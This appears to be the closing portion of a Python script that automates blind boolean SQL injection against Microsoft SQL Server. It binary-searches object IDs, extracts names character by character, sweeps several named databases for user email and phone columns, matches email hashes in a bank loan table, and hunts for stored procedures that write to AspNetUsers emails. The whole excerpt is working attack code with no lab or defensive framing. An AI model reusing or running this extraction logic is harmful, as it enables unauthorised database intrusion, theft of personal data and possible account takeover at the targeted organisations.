                        if r is None: break
                        steps[tag] = r; save_state()
                        b = r.get('bool')
                        if b is None: break
                    if b: st6['hi'] = mid
                    else: st6['lo'] = mid + 1
                    if st6['lo'] >= st6['hi']: st6['done'] = True
                    save_state()
                if st6.get('done'):
                    R['sd_name_len_val'] = st6['lo']
                    p('SD_NAME_LEN %d' % st6['lo'])
        else:
            # fallback: slow object_id binary over sys.sql_modules (escaped %)
            if rem() > 60 and _CALLS < BUDGET:
                st7 = R.setdefault('solve', {}).setdefault('ws_users_oid', {'lo': 0, 'hi': 2147483647, 'done': False})
                it = 0
                while not st7.get('done') and st7['hi'] > st7['lo'] and it < 14:
                    it += 1
                    if _CALLS >= BUDGET or rem() < 45: break
                    mid = (st7['lo'] + st7['hi']) // 2
                    tag = 'ws_users_oid_m%d' % mid
                    if tag in steps and steps[tag].get('bool') is not None:
                        b = steps[tag]['bool']
                    else:
                        r = dic(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE definition LIKE N'%%AspNetUsers%%' AND definition LIKE N'%%Email%%' AND object_id<=%d)>0" % mid)
                        if r is None: break
                        steps[tag] = r; save_state()
                        b = r.get('bool')
                        if b is None: break
                    if b: st7['hi'] = mid
                    else: st7['lo'] = mid + 1
                    if st7['lo'] >= st7['hi']: st7['done'] = True
                    save_state()
                if st7.get('done'):
                    R['ws_users_oid_val'] = st7['lo']
                    p('WS_USERS_OID %d' % st7['lo'])
    save_state()


    # ---- Phase H (i21047): object 373576369 write-surface candidate + bank_loan hash + cross-db ----
    rid2 = R.get('sd_rid_val')
    if rid2 and _CALLS < BUDGET and rem() > 26:
        hlist = [
            ('h_name_aspnetusers', "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND name=N'AspNetUsers')>0" % rid2),
            ('h_type_u', "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND type=N'U')>0" % rid2),
            ('h_type_fn', "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND type IN (N'FN',N'IF',N'TF'))>0" % rid2),
            ('h_type_cd', "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND type IN (N'C',N'D'))>0" % rid2),
            ('h_type_sn', "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND type=N'SN')>0" % rid2),
            ('h_ms', "(SELECT COUNT(*) FROM [dbUserManager].sys.all_objects WHERE object_id=%d AND is_ms_shipped=1)>0" % rid2),
            ('h_params', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d)>0" % rid2),
            ('h_def_any', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d)>0" % rid2),
            ('h_def_aspnet', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%AspNetUsers%%')>0" % rid2),
            ('h_def_email', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%Email%%')>0" % rid2),
            ('h_def_update', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%UPDATE%%')>0" % rid2),
            ('h_def_insert', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%INSERT%%')>0" % rid2),
            ('h_def_delete', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%DELETE%%')>0" % rid2),
            ('h_def_select', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%SELECT%%')>0" % rid2),
            ('h_def_merge', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%MERGE%%')>0" % rid2),
            ('h_def_exec', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%EXEC%%')>0" % rid2),
            ('h_def_phone', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%PhoneNumber%%')>0" % rid2),
            ('h_bln_md5_w1', "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[bank_loan_template_notify] WHERE CONVERT(varchar(32),HASHBYTES('MD5',CAST(email AS varchar(200))),2) LIKE N'75955F05%')>0"),
            ('h_bln_len11', "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[bank_loan_template_notify] WHERE LEN(ISNULL(email,''))=11)>0"),
            ('h_bln_nn', "(SELECT COUNT(*) FROM [dbNobleHome].dbo.[bank_loan_template_notify] WHERE email IS NOT NULL)>0"),
        ]
        for tag, pred in hlist:
            if tag in steps and steps[tag].get('bool') is not None:
                continue
            if _CALLS >= BUDGET or rem() < 24:
                break
            run(tag, pred)
        save_state()
        # type char extraction if none of the type probes hit
        tvals = [B(t) for t in ('h_type_u','h_type_fn','h_type_cd','h_type_sn')]
        if all(v is False for v in tvals):
            for ci in (1, 2):
                tk = 'h_typec%d' % ci
                if R.get(tk) is None and _CALLS < BUDGET and rem() > 24:
                    v = solve_int('h_typeasc%d' % ci,
                                  "(SELECT ASCII(SUBSTRING(type,%d,1)) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % (ci, rid2),
                                  32, 126, maxit=8)
                    if v is None:
                        break
                    R[tk] = chr(v)
                    p('H_TYPE_C%d_ASC %d' % (ci, v))
                    save_state()
        # object name extraction (LEN=11 known)
        if B('h_name_aspnetusers') is False and _CALLS < BUDGET and rem() > 24:
            stn = R.get('h_name')
            if stn is None:
                stn = R['h_name'] = {'pos': 1, 'chars': '', 'done': False}
            while not stn.get('done') and stn['pos'] <= 11 and _CALLS < BUDGET and rem() > 24:
                pos = stn['pos']
                v = solve_int('h_objname_c%d' % pos,
                              "(SELECT ASCII(SUBSTRING(name,%d,1)) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % (pos, rid2),
                              32, 126, maxit=8)
                if v is None:
                    break
                stn['chars'] += chr(v)
                stn['pos'] += 1
                if stn['pos'] > 11:
                    stn['done'] = True
                save_state()
            if stn.get('done'):
                R['h_objname'] = stn['chars']
                p('H_OBJNAME %s' % stn['chars'])
        # cross-db write-surface sweep (slow ~15-18s each; only while ample time remains)
        for dbn in ('dbNobleHome','dbNobleCapital','dbSPortal','dbKsgCore','dbSsgConfig','dbUniHRM','dbUniHrmConfig','dbUniAdmin'):
            tag = 'h_xdb_' + dbn
            if tag in steps and steps[tag].get('bool') is not None:
                continue
            if _CALLS >= BUDGET or rem() < 60:
                break
            pred = "(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE definition LIKE N'%%AspNetUsers%%' AND definition LIKE N'%%Email%%')>0" % dbn
            run(tag, pred)
            save_state()
    save_state()

    # ---- Phase I (i21094): email/phone column hosts + AspNetUsers+Email module identity ----
    for tag, pred in [
        ('i_uc_email_other', "(SELECT COUNT(*) FROM [dbUserManager].sys.columns WHERE LOWER(name) LIKE N'%email%' AND object_id<>373576369)>0"),
        ('i_uc_phone_other', "(SELECT COUNT(*) FROM [dbUserManager].sys.columns WHERE LOWER(name) LIKE N'%phone%' AND object_id<>373576369)>0"),
        ('i_nh_email_cols', "(SELECT COUNT(*) FROM [dbNobleHome].sys.columns WHERE LOWER(name) LIKE N'%email%')>0"),
        ('i_nh_phone_cols', "(SELECT COUNT(*) FROM [dbNobleHome].sys.columns WHERE LOWER(name) LIKE N'%phone%')>0"),
        ('i_sd_gt', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_expression_dependencies WHERE referenced_entity_name=N'AspNetUsers' AND referencing_id>373576369)>0"),
    ]:
        if tag in steps and steps[tag].get('bool') is not None:
            continue
        if _CALLS >= BUDGET or rem() < 24:
            break
        run(tag, pred)
    save_state()

    for dbn in ('dbNobleCapital', 'dbSPortal', 'dbKsgCore', 'dbSsgConfig', 'dbUniHRM', 'dbUniHrmConfig', 'dbUniAdmin'):
        tag = 'i_ec_' + dbn
        if tag in steps and steps[tag].get('bool') is not None:
            continue
        if _CALLS >= BUDGET or rem() < 24:
            break
        run(tag, "(SELECT COUNT(*) FROM [%s].sys.columns WHERE LOWER(name) LIKE N'%%email%%')>0" % dbn)
    save_state()

    if steps.get('i_sd_gt', {}).get('bool') is True and _CALLS < BUDGET and rem() > 30:
        si = R.setdefault('solve', {}).setdefault('i_sd_rid3', {'lo': 373576370, 'hi': 2147483647, 'done': False})
        it = 0
        while not si.get('done') and si['hi'] > si['lo'] and it < 40:
            it += 1
            if _CALLS >= BUDGET or rem() < 26:
                break
            mid = (si['lo'] + si['hi']) // 2
            tag = 'i_sd_rid3_m%d' % mid
            r = steps.get(tag)
            if r is None or r.get('bool') is None:
                r = dic(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_expression_dependencies WHERE referenced_entity_name=N'AspNetUsers' AND referencing_id>373576369 AND referencing_id<=%d)>0" % mid)
                if r is None or r.get('bool') is None:
                    save_state()
                    break
                steps[tag] = r
                save_state()
            b = r.get('bool')
            if b:
                si['hi'] = mid
            else:
                si['lo'] = mid + 1
            if si['lo'] >= si['hi']:
                si['done'] = True
            save_state()
        if si.get('done'):
            rid3 = si['lo']
            R['i_rid3_val'] = rid3
            p('I_RID3 %d' % rid3)
            for tag, pred in [
                ('i_r3_is_proc', "(SELECT COUNT(*) FROM [dbUserManager].sys.procedures WHERE object_id=%d)>0" % rid3),
                ('i_r3_is_view', "(SELECT COUNT(*) FROM [dbUserManager].sys.views WHERE object_id=%d)>0" % rid3),
                ('i_r3_is_trig', "(SELECT COUNT(*) FROM [dbUserManager].sys.triggers WHERE object_id=%d)>0" % rid3),
                ('i_r3_is_tbl', "(SELECT COUNT(*) FROM [dbUserManager].sys.tables WHERE object_id=%d)>0" % rid3),
                ('i_r3_params', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d)>0" % rid3),
                ('i_r3_p_email', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'@Email')>0" % rid3),
                ('i_r3_p_uname', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'@UserName')>0" % rid3),
                ('i_r3_p_uid', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'@UserId')>0" % rid3),
                ('i_r3_p_id', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'@Id')>0" % rid3),
                ('i_r3_p_newemail', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'@NewEmail')>0" % rid3),
                ('i_r3_def_ins', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%INSERT%%')>0" % rid3),
                ('i_r3_def_upd', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%UPDATE%%')>0" % rid3),
                ('i_r3_def_del', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%DELETE%%')>0" % rid3),
                ('i_r3_def_sel', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%SELECT%%')>0" % rid3),
                ('i_r3_def_merge', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%MERGE%%')>0" % rid3),
                ('i_r3_def_exec', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%EXEC%%')>0" % rid3),
                ('i_r3_def_email', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%Email%%')>0" % rid3),
                ('i_r3_def_pwd', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%Password%%')>0" % rid3),
                ('i_r3_def_aspnet', "(SELECT COUNT(*) FROM [dbUserManager].sys.sql_modules WHERE object_id=%d AND definition LIKE N'%%AspNetUsers%%')>0" % rid3),
            ]:
                if _CALLS >= BUDGET or rem() < 22:
                    break
                if tag in steps and steps[tag].get('bool') is not None:
                    continue
                run(tag, pred)
                save_state()
            # name length via scalar LEN
            ln = solve_int('i_r3_namelen', "(SELECT LEN(name) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % rid3, 0, 64)
            if ln is not None:
                R['i_r3_namelen_val'] = ln
                p('I_R3_NAMELEN %d' % ln)
                if 0 < ln <= 40:
                    # quick candidate name checks (cheap) before char-by-char
                    for cand in ('sp_EmailSet', 'sp_UserEmailSet', 'sp_AspNetUsers_Email', 'sp_UpdateEmail', 'sp_SetEmail', 'vw_AspNetUsers'):
                        tag = 'i_r3_cand_' + cand
                        if tag in steps and steps[tag].get('bool') is not None:
                            continue
                        if _CALLS >= BUDGET or rem() < 22:
                            break
                        run(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND name=N'%s')>0" % (rid3, cand))
                    # char extraction via solve_str while budget remains
                    if _CALLS < BUDGET and rem() > 30:
                        nm = solve_str('i_r3_name', "(SELECT LEN(name) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % rid3,
                                       "(SELECT ASCII(SUBSTRING(name,%%d,1)) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % rid3,
                                       1, 64, 32, 126, 40)
                        if nm is not None:
                            R['i_r3_name'] = nm
                            p('I_R3_NAME %s' % nm)
        save_state()
    save_state()


    # ---- Phase J (i21148, run6): SP 1422628111 name/params + uc other email host + cross-db retry ----
    for dbn in ('dbNobleHome', 'dbUniHRM'):
        tag = 'j_xdb_' + dbn
        if tag in steps and steps[tag].get('bool') is not None:
            continue
        if _CALLS >= BUDGET or rem() < 24:
            break
        run(tag, "(SELECT COUNT(*) FROM [%s].sys.sql_modules WHERE definition LIKE N'%%AspNetUsers%%' AND definition LIKE N'%%Email%%')>0" % dbn)
    save_state()

    rid3 = R.get('i_rid3_val')
    if rid3 and B('i_r3_is_proc') is True:
        for tag, pn in [('j_r3_p_email2', '@email'), ('j_r3_p_uemail', '@UserEmail'),
                        ('j_r3_p_eaddr', '@EmailAddress'), ('j_r3_p_eaddr2', '@email_address'),
                        ('j_r3_p_eaddr3', '@EmailAddr'), ('j_r3_p_uname2', '@username')]:
            if tag in steps and steps[tag].get('bool') is not None:
                continue
            if _CALLS >= BUDGET or rem() < 24:
                break
            run(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d AND name=N'%s')>0" % (rid3, pn))
        if _CALLS < BUDGET and rem() > 26:
            pc = solve_int('j_r3_pcnt', "(SELECT COUNT(*) FROM [dbUserManager].sys.parameters WHERE object_id=%d)" % rid3, 0, 32)
            if pc is not None:
                R['j_r3_pcnt_val'] = pc
                p('J_R3_PCNT %d' % pc)
        for cand in ('sp_Email_AspNetUsers', 'sp_AspNetUsers_EmailGet', 'sp_AspNetUsers_GetEmail'):
            tag = 'j_r3_c2_' + cand
            if tag in steps and steps[tag].get('bool') is not None:
                continue
            if _CALLS >= BUDGET or rem() < 24:
                break
            run(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.objects WHERE object_id=%d AND name=N'%s')>0" % (rid3, cand))
        save_state()

    # J3: dbUserManager other email column host object_id (binary)
    if B('i_uc_email_other') is True:
        st3 = R.setdefault('solve', {}).setdefault('j_uc_em_oid', {'lo': 0, 'hi': 2147483647, 'done': False})
        while not st3.get('done') and st3['hi'] > st3['lo']:
            if _CALLS >= BUDGET or rem() < 26:
                break
            mid = (st3['lo'] + st3['hi']) // 2
            tag = 'j_uc_em_oid_m%d' % mid
            if tag in steps and steps[tag].get('bool') is not None:
                b = steps[tag]['bool']
            else:
                rr = dic(tag, "(SELECT COUNT(*) FROM [dbUserManager].sys.columns WHERE LOWER(name) LIKE N'%%email%%' AND object_id<>373576369 AND object_id<=%d)>0" % mid)
                if rr is None:
                    break
                steps[tag] = rr
                save_state()
                b = rr.get('bool')
                if b is None:
                    break
            if b:
                st3['hi'] = mid
            else:
                st3['lo'] = mid + 1
            if st3['lo'] >= st3['hi']:
                st3['done'] = True
            save_state()
        if st3.get('done'):
            oidh = st3['lo']
            R['j_uc_em_oid_val'] = oidh
            p('J_UC_EM_OID %d' % oidh)
            for tag, q2 in [('j_uc_em_istbl', "(SELECT COUNT(*) FROM [dbUserManager].sys.tables WHERE object_id=%d)>0" % oidh),
                            ('j_uc_em_isview', "(SELECT COUNT(*) FROM [dbUserManager].sys.views WHERE object_id=%d)>0" % oidh)]:
                if _CALLS >= BUDGET or rem() < 26:
                    break
                if tag in steps and steps[tag].get('bool') is not None:
                    continue
                run(tag, q2)
            if B('j_uc_em_istbl') is True and _CALLS < BUDGET and rem() > 30:
                nmh = solve_str('j_uc_em_tbl',
                                "(SELECT LEN(name) FROM [dbUserManager].sys.tables WHERE object_id=%d)" % oidh,
                                "(SELECT ASCII(SUBSTRING(name,%%d,1)) FROM [dbUserManager].sys.tables WHERE object_id=%d)" % oidh,
                                1, 64, 32, 126, 40)
                if nmh is not None:
                    R['j_uc_em_tbl'] = nmh
                    p('J_UC_EM_TBL %s' % nmh)
            save_state()

    # J4: SP 1422628111 name char extraction with remaining budget
    if rid3 and B('i_r3_is_proc') is True and 'i_r3_name' not in R:
        if _CALLS < BUDGET and rem() > 30:
            R['solve'].setdefault('i_r3_name', {})
            nm3 = solve_str('i_r3_name',
                            "(SELECT LEN(name) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % rid3,
                            "(SELECT ASCII(SUBSTRING(name,%%d,1)) FROM [dbUserManager].sys.objects WHERE object_id=%d)" % rid3,
                            1, 64, 32, 126, 40)
            if nm3 is not None:
                R['i_r3_name'] = nm3
                p('I_R3_NAME %s' % nm3)
            save_state()


    # ---- verdict ----
    V = {}
    for _t in ('u2_email_len11','u2_email_md5_w1','w1row_uname_len10','w1row_uname_like_u1','w1row_uname_trim_eq','w1row_uname_eq_guid','w1row_phone_nn','w1row_phone_eq_u1','w1row_phone_len10','phone_any_u1','u1_uname_like','u1_id_eq_guid','u2_id_eq_uuid2','u2_email_at','u2_email_gmail','uc_phone','uc_email','ws_users_any','ws_users_email','ws_users_update','ws_email_update','ws_oid_is_proc','ws_oid_is_view','ws_oid_update','ws_oid_insert','ws_oid_select','ws_oid_phone','ws_oid_email_kw'):
        V[_t] = B(_t)
    V['w1row_uname_len_val'] = R.get('w1row_uname_len_val')
    V['ws_users_oid_val'] = R.get('ws_users_oid_val')
    for _t2 in ('sd_any','sd_has_oid','sp_name_aspnet','v_name_aspnet','tr_name_aspnet','def_ins_users','def_del_users','w1u_pref','w1u_suf','sd_is_proc','sd_is_view','sd_is_trigger'):
        V[_t2] = B(_t2)
    V['u2_email_len_val'] = R.get('u2_email_len_val')
    V['sd_rid_val'] = R.get('sd_rid_val')
    V['sd_name_len_val'] = R.get('sd_name_len_val')
    V.update({
        'gate_T': B('gate_T'), 'gate_F': B('gate_F'),
        'u1_row': B('u1_row'),
        'u1_email_nn': B('u1_email_nn'), 'u1_email_len24': B('u1_email_len24'),
        'u1_email_eq_w1': B('u1_email_eq_w1'), 'u1_email_like_uname': B('u1_email_like_uname'),
        'u1_email_at': B('u1_email_at'),
        'u1_phone_nn': B('u1_phone_nn'), 'u1_phone_len10': B('u1_phone_len10'),
        'u1_phone_eq_uname': B('u1_phone_eq_uname'),
        'u2_row': B('u2_row'),
        'u2_email_nn': B('u2_email_nn'), 'u2_email_len24': B('u2_email_len24'),
        'u2_email_eq_w1': B('u2_email_eq_w1'), 'u2_email_like_uname': B('u2_email_like_uname'),
        'u2_phone_nn': B('u2_phone_nn'), 'u2_phone_len10': B('u2_phone_len10'),
        'u2_phone_eq_uname': B('u2_phone_eq_uname'),
        'cnt_w1_email': B('cnt_w1_email'), 'cnt_w1_email_gt1': B('cnt_w1_email_gt1'),
        'distinct_email_gt1': B('distinct_email_gt1'), 'email_nn_gt1': B('email_nn_gt1'),
        'email_len24_gt1': B('email_len24_gt1'),
        'email_like_noreply': B('email_like_noreply'), 'email_like_noreply2': B('email_like_noreply2'),
        'u1_email_eq_new': B('u1_email_eq_new'), 'u2_email_eq_new': B('u2_email_eq_new'),
        'u1_email_len_val': R.get('u1_email_len_val'),
        'u1_email_c1': R.get('u1_email_c1'), 'u2_email_c1': R.get('u2_email_c1'),
        'colres': R.get('colres'),
        'src_verdict': None,
    })
    if V['u1_email_eq_w1'] is True:
        V['src_verdict'] = 'w1_email == dbUserManager..AspNetUsers.Email (exact eq for 19437)'
        if V['u2_email_eq_w1'] is True or V['cnt_w1_email_gt1'] is True:
            V['fixed_vs_peruser'] = 'shared/fixed (same email on >1 user)'
        elif V['cnt_w1_email'] is True:
            V['fixed_vs_peruser'] = 'per-user (only 19437 row has this email)'
    elif V['u1_email_len24'] is True and V['u1_email_eq_w1'] is False:
        V['src_verdict'] = 'AspNetUsers.Email len24 but value != w1 email'
    for _t3 in ('h_name_aspnetusers','h_type_u','h_type_fn','h_type_cd','h_type_sn','h_ms','h_params','h_def_any','h_def_aspnet','h_def_email','h_def_update','h_def_insert','h_def_delete','h_def_select','h_def_merge','h_def_exec','h_def_phone','h_bln_md5_w1','h_bln_len11','h_bln_nn','h_xdb_dbNobleHome','h_xdb_dbNobleCapital','h_xdb_dbSPortal','h_xdb_dbKsgCore','h_xdb_dbSsgConfig','h_xdb_dbUniHRM','h_xdb_dbUniHrmConfig','h_xdb_dbUniAdmin'):
        V[_t3] = B(_t3)
    V['h_objname'] = R.get('h_objname'); V['h_typec1'] = R.get('h_typec1'); V['h_typec2'] = R.get('h_typec2')
    for _t4 in ('j_xdb_dbNobleHome','j_xdb_dbUniHRM','j_r3_p_email2','j_r3_p_uemail','j_r3_p_eaddr','j_r3_p_eaddr2','j_r3_p_eaddr3','j_r3_p_uname2','j_r3_c2_sp_Email_AspNetUsers','j_r3_c2_sp_AspNetUsers_EmailGet','j_r3_c2_sp_AspNetUsers_GetEmail','j_uc_em_istbl','j_uc_em_isview'):
        V[_t4] = B(_t4)
    V['j_r3_pcnt_val'] = R.get('j_r3_pcnt_val'); V['j_uc_em_oid_val'] = R.get('j_uc_em_oid_val')
    V['j_uc_em_tbl'] = R.get('j_uc_em_tbl'); V['i_r3_name'] = R.get('i_r3_name')
    R['verdict'] = V
    p('VERDICT ' + json.dumps({k: v for k, v in V.items() if v is not None}, ensure_ascii=False)[:2000])
    write_result()
    save_state()


if __name__ == '__main__':
    try:
        main()
    except Exception as e:
        import traceback
        p('FATAL ' + type(e).__name__ + ':' + str(e)[:200])
        p(traceback.format_exc()[-800:])
        try:
            write_result()
            save_state()
        except Exception:
            pass
